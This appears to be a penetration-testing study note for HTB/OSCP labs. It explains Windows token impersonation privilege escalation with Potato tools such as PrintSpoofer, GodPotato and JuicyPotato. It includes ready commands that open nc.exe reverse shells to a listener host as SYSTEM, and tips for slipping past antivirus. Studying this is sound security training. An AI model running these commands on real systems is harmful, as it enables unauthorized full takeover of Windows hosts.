---
tags: [privesc-windows]
---
# Token Impersonation & the "Potato" Attacks

> If `whoami /priv` shows **SeImpersonatePrivilege**, you are one binary away from SYSTEM. This is the most
> common Windows service-account privesc on HTB/OSCP.
> Related: [[Windows PrivEsc MOC]] · [[1433 - MSSQL]] · [[5985 - WinRM]]

## Why SeImpersonate = SYSTEM
Windows services (IIS, MSSQL, etc.) run as accounts like `iis apppool\...` or `nt service\mssqlserver`. These
low-privilege service accounts hold **SeImpersonatePrivilege** — the right to impersonate a client that connects
to them. The Potato exploits **trick a SYSTEM process into authenticating to your local listener**, then
**impersonate that SYSTEM token** to run your command as SYSTEM. You "borrow" SYSTEM's token.

You get here whenever your shell is a service account: after MSSQL `xp_cmdshell` (→ [[1433 - MSSQL]]), a web-app
RCE running as the IIS pool, an exploited service, etc.

## Confirm the privilege
```cmd
whoami /priv
```
Look for `SeImpersonatePrivilege` or `SeAssignPrimaryTokenPrivilege` = **Enabled**. If present → Potato.

## Which Potato to use (they target different OS versions/coercion methods)
| Tool | Use when |
|---|---|
| **PrintSpoofer** | Modern Windows 10/11/Server 2016-2022, spooler service present. Reliable default. |
| **GodPotato** | Very broad coverage (Win8–11, Server 2012–2022), .NET based. Great modern go-to. |
| **JuicyPotatoNG** | Newer version of JuicyPotato for recent builds. |
| **RoguePotato** | When JuicyPotato is patched; needs a redirector on 135. |
| **JuicyPotato** | Older Windows (Server 2016 and earlier, Win10 < 1809). |
| **SweetPotato** | Bundles several techniques; pick automatically. |

## Run it (get a SYSTEM shell)
```cmd
:: PrintSpoofer — run a command / pop a shell as SYSTEM:
PrintSpoofer64.exe -i -c cmd
PrintSpoofer64.exe -c "C:\Temp\nc.exe LHOST 443 -e cmd.exe"     :: reverse shell as SYSTEM

:: GodPotato (needs .NET; specify the version):
GodPotato-NET4.exe -cmd "cmd /c whoami"
GodPotato-NET4.exe -cmd "C:\Temp\nc.exe -e cmd.exe LHOST 443"

:: JuicyPotato (older): needs a CLSID for the OS
JuicyPotato.exe -l 1337 -p C:\Temp\rev.bat -t * -c {CLSID}
```
Transfer the chosen binary first (→ [[File Transfers]]); start your listener (→ [[Reverse and Bind Shells]]).
Verify with `whoami` → `nt authority\system`.

## If you DON'T have SeImpersonate
- **SeBackupPrivilege / SeRestorePrivilege** → different path: read SAM/SYSTEM or overwrite files.
  → [[Credential Hunting Windows]]
- **SeDebugPrivilege** → inject into a SYSTEM process (mimikatz/`procdump`).
- No special privs → pivot to [[Service Exploits]], [[Registry and AlwaysInstallElevated]], or creds.

## Pitfalls  #rabbit-hole
- Wrong bitness (x86 potato on x64) → fails. Match the architecture (`echo %PROCESSOR_ARCHITECTURE%`).
- Wrong .NET version for GodPotato (`-NET2`/`-NET4`) → won't run; check installed .NET.
- Spooler disabled → PrintSpoofer fails; use GodPotato/RoguePotato instead.
- AV eats the potato binary → rename, run in-memory, or use a less-signatured variant. → [[File Transfers]]
- JuicyPotato needs the right **CLSID** for the exact OS build — look up the CLSID list; or just use GodPotato.
